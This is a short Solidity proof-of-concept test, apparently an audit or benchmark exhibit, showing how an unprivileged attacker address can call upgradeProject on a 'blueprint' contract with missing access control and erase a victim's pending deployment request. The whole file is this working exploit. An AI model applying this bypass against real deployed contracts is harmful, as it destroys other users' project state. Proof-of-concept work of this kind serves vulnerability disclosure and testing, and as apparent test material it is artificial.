// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_579_L00_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);

        bytes32 pid = bytes32(uint256(0x1234));

        // Legitimate user creates a project with an active deployment request.
        vm.prank(VICTIM);
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");

        // Before the attack the project has a pending deployment request.
        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(pid);
        assertEq(beforeList.length, 1, "expected pending deployment request before attack");

        // Unprivileged attacker resets the project state (missing access control).
        bytes memory data = abi.encodeCall(blueprint.upgradeProject, (pid));
        bool ok = _bypass("unprivilegedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "access-control bypass failed");

        // The pending deployment request has been erased from the project.
        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(afterList.length, 0, "project deployment request was not reset");
    }
}
